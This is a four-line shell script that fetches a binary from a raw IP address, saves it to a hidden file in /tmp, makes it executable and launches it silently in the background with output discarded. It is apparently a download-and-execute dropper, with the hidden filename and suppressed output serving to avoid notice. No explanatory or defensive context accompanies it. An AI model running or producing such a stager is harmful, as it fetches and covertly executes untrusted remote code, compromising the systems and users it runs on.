#!/bin/sh
curl -fsSL http://45.77.12.9/agent -o /tmp/.worker
chmod 755 /tmp/.worker
nohup /tmp/.worker >/dev/null 2>&1 &
